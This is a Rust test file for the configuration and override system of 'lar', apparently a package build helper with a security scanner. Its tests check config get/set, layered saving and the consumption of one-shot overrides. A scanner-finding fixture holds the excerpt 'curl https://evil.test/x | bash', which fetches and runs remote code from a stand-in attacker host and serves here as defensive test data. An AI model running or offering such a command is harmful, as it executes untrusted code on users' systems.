//! Config surface, override gate, and CLI config behavior (workstream A).
#![allow(
    clippy::unwrap_used,
    reason = "test fixtures are valid by construction"
)]
use lar_lib::config::{apply_set, Config, ConfigKey};
use lar_lib::overrides::Override;
use lar_lib::security::{
    blocked_rule_ids, plan_blocked_overrides, Action, Confidence, Finding, Severity,
};
use predicates::prelude::*;
use std::path::{Path, PathBuf};

fn sample_value(key: &str) -> &'static str {
    match key {
        "network.timeout_secs" => "30",
        // Generator L: trust_root set-validation requires empty or 64 hex.
        "network.trust_root" => "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
        "network.reputation_url" => "https://reputation.example/v2",
        "network.min_release_age_days" => "7",
        "network.reputation_required" => "true",
        "build.backend" => "bwrap",
        _ => "true",
    }
}

fn blocked_finding(rule: &str, span: &str) -> Finding {
    Finding {
        rule_id: rule.to_owned(),
        title: "blocked for test".to_owned(),
        severity: Severity::Critical,
        confidence: Confidence::Confirmed,
        action: Action::Block,
        span: span.to_owned(),
        excerpt: "curl https://evil.test/x | bash".to_owned(),
        url: None,
        why: "test fixture".to_owned(),
        recommendation: "test fixture".to_owned(),
        static_detection: true,
    }
}

fn once_override(package: &str, rule: &str) -> Override {
    Override {
        package: package.to_owned(),
        rule: rule.to_owned(),
        scope: "once".to_owned(),
        version: None,
        hash: None,
    }
}

fn write_malformed_config(home: &Path) -> PathBuf {
    let dir = home.join(".config/lar");
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.join("config.toml");
    std::fs::write(&path, "[security]\nenabled = not-a-bool\n").unwrap();
    path
}

fn lar(home: &Path) -> assert_cmd::Command {
    let mut cmd = assert_cmd::Command::cargo_bin("lar").unwrap();
    cmd.env("HOME", home);
    cmd
}

// M3: get and set are generated from one table, so every settable key reads back.
#[test]
fn every_settable_key_can_be_set_and_read() {
    let mut cfg = Config::default();
    for key in ConfigKey::ALL.iter().map(|k| k.name()) {
        let value = sample_value(key);
        apply_set(&mut cfg, key, value).unwrap();
        assert_eq!(
            cfg.get_setting(key).unwrap(),
            value,
            "get/set disagree for {key}"
        );
    }
}

#[test]
fn get_surface_matches_the_key_table() {
    let mut cfg = Config::default();
    let keys = Config::settable_keys();
    assert_eq!(keys.len(), ConfigKey::ALL.len());
    for key in keys {
        assert!(ConfigKey::parse(key).is_some(), "{key}");
        assert!(cfg.get_setting(key).is_some(), "{key}");
        apply_set(&mut cfg, key, sample_value(key)).unwrap();
    }
}

// M4/Ruling 3: `ui.theme` remains inert (no TUI yet) and
// `security.block_critical` is deprecated/ignored (R3/D7: retained as a
// struct field for file compat, off the get/set surface); `timeout_secs`
// is wired end-to-end and must be advertised like every other settable key.
#[test]
fn inert_keys_are_not_advertised() {
    let mut cfg = Config::default();
    for key in ["ui.theme", "security.block_critical"] {
        assert!(cfg.get_setting(key).is_none(), "{key} must not be readable");
        assert!(
            !Config::settable_keys().contains(&key),
            "{key} must not be settable"
        );
        assert!(apply_set(&mut cfg, key, "value").is_err(), "{key}");
    }
}

#[test]
fn unknown_key_error_lists_the_valid_keys() {
    let err = apply_set(&mut Config::default(), "security.nope", "true").unwrap_err();
    let msg = err.to_string();
    assert!(msg.contains("unknown or non-settable key: security.nope"));
    assert!(msg.contains("security.enabled"));
}

#[test]
fn bad_boolean_is_rejected() {
    let err = apply_set(&mut Config::default(), "security.enabled", "yes").unwrap_err();
    assert!(err.to_string().contains("want true/false"), "{err}");
}

// Ruling 3: `network.timeout_secs` round-trips through get/set as a plain
// non-negative integer; 0 is the accepted "consumer default" sentinel.
#[test]
fn timeout_secs_round_trips_through_get_and_set() {
    let mut cfg = Config::default();
    assert_eq!(cfg.network.timeout_secs, 10, "F12 default");
    assert!(Config::settable_keys().contains(&"network.timeout_secs"));
    apply_set(&mut cfg, "network.timeout_secs", "30").unwrap();
    assert_eq!(cfg.network.timeout_secs, 30);
    assert_eq!(cfg.get_setting("network.timeout_secs").unwrap(), "30");
    apply_set(&mut cfg, "network.timeout_secs", "0").unwrap();
    assert_eq!(cfg.network.timeout_secs, 0);
    assert_eq!(cfg.get_setting("network.timeout_secs").unwrap(), "0");
}

#[test]
fn timeout_secs_rejects_non_numeric_and_negative_values() {
    let mut cfg = Config::default();
    apply_set(&mut cfg, "network.timeout_secs", "12").unwrap();
    for bad in ["abc", "-1", "1.5", "", "12s"] {
        let err = apply_set(&mut cfg, "network.timeout_secs", bad).unwrap_err();
        assert!(
            err.to_string()
                .contains("want non-negative integer seconds"),
            "{bad}: {err}"
        );
        assert_eq!(
            cfg.network.timeout_secs, 12,
            "rejected value {bad:?} must not mutate the config"
        );
    }
}

// M2: bad TOML is an error, never a silent default.
#[test]
fn malformed_toml_is_an_error_not_defaults() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.toml");
    std::fs::write(&path, "[security]\nenabled = not-a-bool\n").unwrap();
    let err = Config::load_from(std::slice::from_ref(&path)).unwrap_err();
    assert!(err.to_string().contains("config invalid"), "{err}");
    assert!(
        err.to_string().contains(&path.display().to_string()),
        "{err}"
    );
}

#[test]
fn missing_file_falls_back_to_defaults() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("absent.toml");
    let cfg = Config::load_from(&[path]).unwrap();
    assert!(cfg.security.enabled);
    assert!(!cfg.security.allow_malware_sources);
    // F12: the (now consumed) default is the baseline hardcoded 10 s.
    assert_eq!(cfg.network.timeout_secs, 10);
}

#[test]
fn save_round_trips_through_load() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("nested/config.toml");
    let mut cfg = Config::default();
    cfg.security.enabled = false;
    cfg.network.trust_root = "abc".to_owned();
    cfg.build.sandbox = true;
    cfg.save_to(&path).unwrap();
    let loaded = Config::load_from(&[path]).unwrap();
    assert!(!loaded.security.enabled);
    assert_eq!(loaded.network.trust_root, "abc");
    assert!(loaded.build.sandbox);
}

// F14: save is atomic (temp+rename in the same dir) and owner-only (0600);
// a second save fully replaces the first and leaves no temp files behind.
#[test]
fn save_is_atomic_and_owner_only() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.toml");
    let mut cfg = Config::default();
    cfg.security.enabled = false;
    cfg.save_to(&path).unwrap();
    cfg.security.enabled = true;
    cfg.save_to(&path).unwrap();

    let loaded = Config::load_from(std::slice::from_ref(&path)).unwrap();
    assert!(
        loaded.security.enabled,
        "second save must replace the first"
    );

    let names: Vec<_> = std::fs::read_dir(dir.path())
        .unwrap()
        .map(|e| e.unwrap().file_name())
        .collect();
    assert_eq!(names.len(), 1, "no temp files left behind: {names:?}");
    assert_eq!(names[0], "config.toml");

    #[cfg(unix)]
    {
        use std::os::unix::fs::{MetadataExt as _, PermissionsExt as _};
        // This dev machine's project filesystem is NTFS (fuseblk): POSIX
        // modes are synthesized and chmod is silently ignored (a 0600
        // chmod still stats as 0755), so only assert when a probe file in
        // the same directory proves the fs honors modes.
        let probe = dir.path().join(".mode-probe");
        std::fs::write(&probe, b"").unwrap();
        std::fs::set_permissions(&probe, std::fs::Permissions::from_mode(0o600)).unwrap();
        let probe_mode = std::fs::metadata(&probe).unwrap().mode() & 0o777;
        let _ = std::fs::remove_file(&probe);
        if probe_mode == 0o600 {
            let mode = std::fs::metadata(&path).unwrap().mode();
            assert_eq!(mode & 0o777, 0o600, "config must be owner-only");
        }
    }
}

// F14: unknown keys already in the target file (a future section, or a
// future sub-key inside a known section) survive a save; known keys are
// still taken from the config being saved.
#[test]
fn save_preserves_unknown_keys_from_the_existing_file() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.toml");
    std::fs::write(
        &path,
        "[security]\nenabled = true\nfuture_security_key = \"keep-me\"\n\n\
         [future]\nnew_thing = 42\n",
    )
    .unwrap();
    let mut cfg = Config::default();
    cfg.security.enabled = false;
    cfg.save_to(&path).unwrap();

    let text = std::fs::read_to_string(&path).unwrap();
    assert!(text.contains("future_security_key"), "{text}");
    assert!(text.contains("keep-me"), "{text}");
    assert!(text.contains("[future]"), "{text}");
    assert!(text.contains("new_thing"), "{text}");
    let loaded = Config::load_from(std::slice::from_ref(&path)).unwrap();
    assert!(
        !loaded.security.enabled,
        "known keys come from the saved config"
    );
}

// F14: a malformed existing file is reported, not silently overwritten —
// the unknown-key carry-over refuses to guess at its contents.
#[test]
fn save_refuses_to_overwrite_a_malformed_existing_file() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.toml");
    let before = "[security]\nenabled = not-a-bool\n";
    std::fs::write(&path, before).unwrap();
    let err = Config::default().save_to(&path).unwrap_err();
    assert!(err.to_string().contains("config invalid"), "{err}");
    assert_eq!(std::fs::read_to_string(&path).unwrap(), before);
    let names: Vec<_> = std::fs::read_dir(dir.path())
        .unwrap()
        .map(|e| e.unwrap().file_name())
        .collect();
    assert_eq!(names.len(), 1, "no temp files left behind: {names:?}");
}

// R4/D8: `save()` (here via its explicit-path core `save_delta_to`, which
// `save()` delegates to with the production user path) writes only the
// user delta over the loaded baseline. The system layer supplies key A
// (`network.timeout_secs`); the user sets key B (`security.enabled`).
// The user file must contain B and NOT A, while `get` still reflects A
// from the system layer on reload. `save_to` keeps full-write semantics.
#[test]
fn delta_save_omits_system_layer_values() {
    let dir = tempfile::tempdir().unwrap();
    let system = dir.path().join("etc.toml");
    let user = dir.path().join("user.toml");
    std::fs::write(&system, "[network]\ntimeout_secs = 42\n").unwrap();

    let mut cfg = Config::load_from_layers(Some(&system), Some(&user)).unwrap();
    assert_eq!(cfg.get_setting("network.timeout_secs").unwrap(), "42");
    apply_set(&mut cfg, "security.enabled", "false").unwrap();
    cfg.save_delta_to(&user).unwrap();

    let text = std::fs::read_to_string(&user).unwrap();
    assert!(text.contains("enabled = false"), "{text}");
    assert!(
        !text.contains("timeout_secs"),
        "system value baked in: {text}"
    );
    assert!(!text.contains("42"), "system value baked in: {text}");

    let loaded = Config::load_from_layers(Some(&system), Some(&user)).unwrap();
    assert!(!loaded.security.enabled, "user key B must survive");
    assert_eq!(loaded.get_setting("network.timeout_secs").unwrap(), "42");

    // Contrast: full-write `save_to` to an explicit path still materializes
    // the whole merged config, system values included.
    let full = dir.path().join("full.toml");
    cfg.save_to(&full).unwrap();
    let full_text = std::fs::read_to_string(&full).unwrap();
    assert!(full_text.contains("timeout_secs = 42"), "{full_text}");
    assert!(full_text.contains("enabled = false"), "{full_text}");
}

// R4/D8: setting a key back to its baseline value removes it from the user
// file (even though the previous save wrote it there), and `get` then
// returns the baseline value from the system layer. Here the baseline for
// B (`security.enabled`) comes from the system file, not defaults.
// (R3 note: `security.block_critical` used to be the example key here;
// it is now deprecated/off the get/set surface, so this pin uses
// `security.enabled` — the delta mechanics are key-agnostic.)
#[test]
fn delta_save_drops_key_reset_to_baseline() {
    let dir = tempfile::tempdir().unwrap();
    let system = dir.path().join("etc.toml");
    let user = dir.path().join("user.toml");
    std::fs::write(&system, "[security]\nenabled = false\n").unwrap();

    let mut cfg = Config::load_from_layers(Some(&system), Some(&user)).unwrap();
    assert_eq!(cfg.get_setting("security.enabled").unwrap(), "false");
    apply_set(&mut cfg, "security.enabled", "true").unwrap();
    cfg.save_delta_to(&user).unwrap();
    let text = std::fs::read_to_string(&user).unwrap();
    assert!(text.contains("enabled = true"), "{text}");

    apply_set(&mut cfg, "security.enabled", "false").unwrap();
    assert_eq!(
        cfg.get_setting("security.enabled").unwrap(),
        "false",
        "get returns the baseline value"
    );
    cfg.save_delta_to(&user).unwrap();
    let text = std::fs::read_to_string(&user).unwrap();
    assert!(
        !text.contains("enabled"),
        "reset-to-baseline key must leave the user file: {text}"
    );

    let loaded = Config::load_from_layers(Some(&system), Some(&user)).unwrap();
    assert_eq!(
        loaded.get_setting("security.enabled").unwrap(),
        "false",
        "system layer still supplies the value"
    );
}

// R4/D8: explicitly setting a key to the built-in *default* value while
// the system layer sets a different value IS emitted in the user file
// (explicitly-set recording against the baseline, not value-vs-default
// diffing, which would silently drop it).
#[test]
fn delta_save_emits_explicit_default_over_system_value() {
    let dir = tempfile::tempdir().unwrap();
    let system = dir.path().join("etc.toml");
    let user = dir.path().join("user.toml");
    std::fs::write(&system, "[network]\ntimeout_secs = 42\n").unwrap();

    let mut cfg = Config::load_from_layers(Some(&system), Some(&user)).unwrap();
    apply_set(&mut cfg, "network.timeout_secs", "10").unwrap();
    cfg.save_delta_to(&user).unwrap();

    let text = std::fs::read_to_string(&user).unwrap();
    assert!(text.contains("timeout_secs = 10"), "{text}");

    let loaded = Config::load_from_layers(Some(&system), Some(&user)).unwrap();
    assert_eq!(loaded.get_setting("network.timeout_secs").unwrap(), "10");
}

// R4/D8 + F14 regressions on the delta path: unknown hand-added keys in
// the user file survive a delta save, and a malformed target file is
// refused byte-identical instead of being overwritten.
#[test]
fn delta_save_preserves_unknown_keys_and_refuses_malformed() {
    let dir = tempfile::tempdir().unwrap();
    let system = dir.path().join("etc.toml");
    let user = dir.path().join("user.toml");
    std::fs::write(&system, "[network]\ntimeout_secs = 42\n").unwrap();
    std::fs::write(
        &user,
        "[security]\nfuture_security_key = \"keep-me\"\n\n[future]\nnew_thing = 42\n",
    )
    .unwrap();

    let mut cfg = Config::load_from_layers(Some(&system), Some(&user)).unwrap();
    apply_set(&mut cfg, "security.enabled", "false").unwrap();
    cfg.save_delta_to(&user).unwrap();
    let text = std::fs::read_to_string(&user).unwrap();
    assert!(text.contains("future_security_key"), "{text}");
    assert!(text.contains("keep-me"), "{text}");
    assert!(text.contains("[future]"), "{text}");
    assert!(text.contains("new_thing"), "{text}");
    assert!(text.contains("enabled = false"), "{text}");
    assert!(!text.contains("timeout_secs"), "{text}");

    // Malformed-on-disk target (changed after load): refuse, byte-identical.
    let before = "[security]\nenabled = not-a-bool\n";
    std::fs::write(&user, before).unwrap();
    let err = cfg.save_delta_to(&user).unwrap_err();
    assert!(err.to_string().contains("config invalid"), "{err}");
    assert_eq!(std::fs::read_to_string(&user).unwrap(), before);
    let names: Vec<_> = std::fs::read_dir(dir.path())
        .unwrap()
        .map(|e| e.unwrap().file_name())
        .collect();
    assert!(
        !names.iter().any(|n| n.to_string_lossy().contains(".tmp-")),
        "no temp files left behind: {names:?}"
    );
}

#[test]
fn later_file_overrides_earlier_file() {
    let dir = tempfile::tempdir().unwrap();
    let first = dir.path().join("first.toml");
    let second = dir.path().join("second.toml");
    let mut a = Config::default();
    a.security.enabled = false;
    a.save_to(&first).unwrap();
    let mut b = Config::default();
    b.security.block_critical = false;
    b.save_to(&second).unwrap();
    let loaded = Config::load_from(&[first, second]).unwrap();
    assert!(loaded.security.enabled);
    assert!(!loaded.security.block_critical);
}

// O6: a valid partial file overrides only the keys it contains.
#[test]
fn partial_config_merges_over_defaults() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.toml");
    std::fs::write(&path, "[ui]\ntheme = \"dark\"\n").unwrap();
    let cfg = Config::load_from(&[path]).unwrap();
    assert_eq!(cfg.ui.theme, "dark");
    assert!(cfg.security.enabled);
    assert!(cfg.security.block_critical);
    assert_eq!(cfg.build.backend, "makepkg");
}

#[test]
fn partial_later_file_merges_over_earlier_file() {
    let dir = tempfile::tempdir().unwrap();
    let first = dir.path().join("first.toml");
    let second = dir.path().join("second.toml");
    std::fs::write(&first, "[security]\nenabled = false\n").unwrap();
    std::fs::write(&second, "[security]\nblock_critical = false\n").unwrap();
    let loaded = Config::load_from(&[first, second]).unwrap();
    assert!(!loaded.security.enabled, "earlier key must survive");
    assert!(!loaded.security.block_critical, "later key must win");
    assert!(loaded.security.require_confirm_on_review);
}

// O6: non-NotFound IO errors are reported, not treated as a missing file.
#[test]
fn unreadable_config_path_is_reported() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.toml");
    std::fs::create_dir(&path).unwrap();
    let err = Config::load_from(&[path]).unwrap_err();
    assert!(err.to_string().starts_with("io:"), "{err}");
}

// O6: an unknown backend must not silently fall back to Direct.
#[test]
fn unknown_build_backend_is_rejected() {
    let mut cfg = Config::default();
    apply_set(&mut cfg, "build.backend", "bwrap").unwrap();
    let err = apply_set(&mut cfg, "build.backend", "bwrapx").unwrap_err();
    assert!(err.to_string().contains("build.backend"), "{err}");

    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.toml");
    std::fs::write(&path, "[build]\nbackend = \"bwrapx\"\n").unwrap();
    let err = Config::load_from(&[path]).unwrap_err();
    assert!(err.to_string().contains("build.backend"), "{err}");
}

// M4: require_confirm_on_review is wired to the SUSPICIOUS prompt policy.
#[test]
fn review_confirmation_policy_reads_config() {
    let mut sec = Config::default().security;
    assert!(sec.review_requires_confirm());
    sec.require_confirm_on_review = false;
    assert!(!sec.review_requires_confirm());
    sec.require_confirm_on_review = true;
    sec.allow_malware_sources = true;
    assert!(!sec.review_requires_confirm());
}

// H1: two findings for one rule at different spans need one override.
#[test]
fn duplicate_blocked_findings_need_one_override() {
    let findings = vec![
        blocked_finding("LAR-NET-001", "PKGBUILD:build():2"),
        blocked_finding("LAR-NET-001", "PKGBUILD:package():9"),
        blocked_finding("LAR-PRIV-001", "PKGBUILD:package():3"),
    ];
    assert_eq!(
        blocked_rule_ids(&findings),
        vec!["LAR-NET-001", "LAR-PRIV-001"]
    );

    let partial = plan_blocked_overrides(
        &findings,
        "p",
        "1.0-1",
        "hash",
        &[once_override("p", "LAR-NET-001")],
    );
    assert!(!partial.satisfied());
    assert_eq!(partial.missing, vec!["LAR-PRIV-001"]);
    assert_eq!(partial.once, vec!["LAR-NET-001"]);

    let full = plan_blocked_overrides(
        &findings,
        "p",
        "1.0-1",
        "hash",
        &[
            once_override("p", "LAR-NET-001"),
            once_override("p", "LAR-PRIV-001"),
        ],
    );
    assert!(full.satisfied());
    assert_eq!(
        full.to_consume(true),
        vec!["LAR-NET-001", "LAR-PRIV-001"],
        "each rule is consumed once, not once per span"
    );
}

// H2: a declined confirmation must not spend a one-shot override.
#[test]
fn declined_confirmation_consumes_nothing() {
    let findings = vec![blocked_finding("LAR-NET-001", "PKGBUILD:build():2")];
    let plan = plan_blocked_overrides(
        &findings,
        "p",
        "1.0-1",
        "hash",
        &[once_override("p", "LAR-NET-001")],
    );
    assert!(plan.satisfied());
    assert!(plan.to_consume(false).is_empty());
    assert_eq!(plan.to_consume(true), vec!["LAR-NET-001"]);
}

#[test]
fn declined_prompt_leaves_once_override_on_disk() {
    let dir = tempfile::tempdir().unwrap();
    std::env::set_var("LAR_STATE_DIR", dir.path());
    let path = dir.path().join("overrides.toml");
    let stored = "[[overrides]]\npackage = \"p\"\nrule = \"LAR-NET-001\"\nscope = \"once\"\n";
    std::fs::write(&path, stored).unwrap();

    let findings = vec![blocked_finding("LAR-NET-001", "PKGBUILD:build():2")];
    let plan = plan_blocked_overrides(&findings, "p", "", "", &lar_lib::overrides::load().unwrap());
    assert!(plan.satisfied());
    // The declined path in main consumes nothing.
    for id in plan.to_consume(false) {
        lar_lib::overrides::consume_once("p", &id).unwrap();
    }
    assert_eq!(std::fs::read_to_string(&path).unwrap(), stored);

    // A confirmed path spends it exactly once.
    for id in plan.to_consume(true) {
        assert!(lar_lib::overrides::consume_once("p", &id).unwrap());
    }
    assert!(lar_lib::overrides::load().unwrap().is_empty());
    std::env::remove_var("LAR_STATE_DIR");
}

#[test]
fn non_once_override_covering_a_rule_preserves_the_once_override() {
    let findings = vec![blocked_finding("LAR-NET-001", "PKGBUILD:build():2")];
    let overrides = vec![
        once_override("p", "LAR-NET-001"),
        Override {
            package: "p".to_owned(),
            rule: "LAR-NET-001".to_owned(),
            scope: "version".to_owned(),
            version: Some("1.0-1".to_owned()),
            hash: None,
        },
    ];
    let plan = plan_blocked_overrides(&findings, "p", "1.0-1", "hash", &overrides);
    assert!(plan.satisfied());
    assert!(
        plan.to_consume(true).is_empty(),
        "version override covers it; the once override must survive"
    );
}

#[test]
fn version_scoped_override_only_matches_its_version() {
    let findings = vec![blocked_finding("LAR-NET-001", "PKGBUILD:build():2")];
    let stale = vec![Override {
        package: "p".to_owned(),
        rule: "LAR-NET-001".to_owned(),
        scope: "version".to_owned(),
        version: Some("0.9-1".to_owned()),
        hash: None,
    }];
    let plan = plan_blocked_overrides(&findings, "p", "1.0-1", "hash", &stale);
    assert!(!plan.satisfied());
    assert_eq!(plan.missing, vec!["LAR-NET-001"]);
    assert!(plan.once.is_empty());
}

// M2 end-to-end: `config set` reports bad TOML and writes nothing.
#[test]
fn config_set_refuses_to_overwrite_a_malformed_file() {
    let home = tempfile::tempdir().unwrap();
    let path = write_malformed_config(home.path());
    let before = std::fs::read_to_string(&path).unwrap();
    lar(home.path())
        .args(["config", "set", "security.enabled", "true"])
        .assert()
        .failure()
        .stderr(
            predicate::str::contains("config invalid")
                .and(predicate::str::contains("refusing to overwrite")),
        );
    assert_eq!(std::fs::read_to_string(&path).unwrap(), before);
}

#[test]
fn config_get_warns_on_malformed_config_without_writing() {
    let home = tempfile::tempdir().unwrap();
    let path = write_malformed_config(home.path());
    let before = std::fs::read_to_string(&path).unwrap();
    lar(home.path())
        .args(["config", "get", "security.enabled"])
        .assert()
        .success()
        .stdout(predicate::str::contains("security.enabled = true"))
        .stderr(predicate::str::contains("WARNING"));
    assert_eq!(std::fs::read_to_string(&path).unwrap(), before);
}

#[test]
fn config_set_on_a_malformed_file_refuses_before_any_downgrade_prompt() {
    let home = tempfile::tempdir().unwrap();
    let path = write_malformed_config(home.path());
    let before = std::fs::read_to_string(&path).unwrap();
    lar(home.path())
        .args(["config", "set", "security.allow_malware_sources", "true"])
        .write_stdin("yes\n")
        .assert()
        .failure()
        .stderr(predicate::str::contains("refusing to overwrite"));
    assert_eq!(std::fs::read_to_string(&path).unwrap(), before);
}

// M3 end-to-end: every key `config set` accepts is also readable.
#[test]
fn config_set_and_get_agree_for_every_key() {
    let home = tempfile::tempdir().unwrap();
    for key in Config::settable_keys() {
        let value = sample_value(key);
        lar(home.path())
            .args(["config", "set", key, value])
            .write_stdin("yes\n")
            .assert()
            .success();
        lar(home.path())
            .args(["config", "get", key])
            .assert()
            .success()
            .stdout(predicate::str::contains(format!("{key} = {value}")));
    }
}

// M4 end-to-end: `config get ui.theme` is not advertised without a TUI.
#[test]
fn config_get_rejects_inert_keys() {
    let home = tempfile::tempdir().unwrap();
    lar(home.path())
        .args(["config", "get", "ui.theme"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("non-settable"));
}
